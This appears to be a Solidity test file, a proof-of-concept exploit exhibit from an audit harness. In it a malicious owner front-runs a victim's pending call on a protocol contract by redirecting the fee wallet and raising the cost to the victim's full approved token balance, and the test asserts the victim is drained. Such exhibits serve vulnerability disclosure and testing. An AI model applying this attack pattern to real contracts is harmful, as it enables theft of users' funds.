// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9004_L01_r1 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xCAFE);
    bytes32 constant PROJECT_ID = keccak256("frontrun-project");

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _impact("cond_front_run", 1);

        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setup();
        _attack();
        _assertImpact();
    }

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Malicious owner takes over
        blueprint.transferOwnership(ATTACKER);
    }

    function _attack() private {
        // Front-run: redirect fees and inflate cost to victim's full balance
        vm.startPrank(ATTACKER);
        blueprint.setFeeCollectionWalletAddress(ATTACKER);
        blueprint.setCreateAgentTokenCost(address(mockToken), 1000e18);
        vm.stopPrank();

        // Victim's pending call executes against inflated cost and redirected wallet
        vm.prank(VICTIM);
        blueprint.createAgentWithToken(
            PROJECT_ID,
            "base64Proposal",
            address(0),
            "https://server",
            address(mockToken)
        );
    }

    function _assertImpact() private view {
        assertEq(mockToken.balanceOf(VICTIM), 0, "victim drained");
        assertEq(mockToken.balanceOf(ATTACKER), 1000e18, "attacker gained");
    }
}
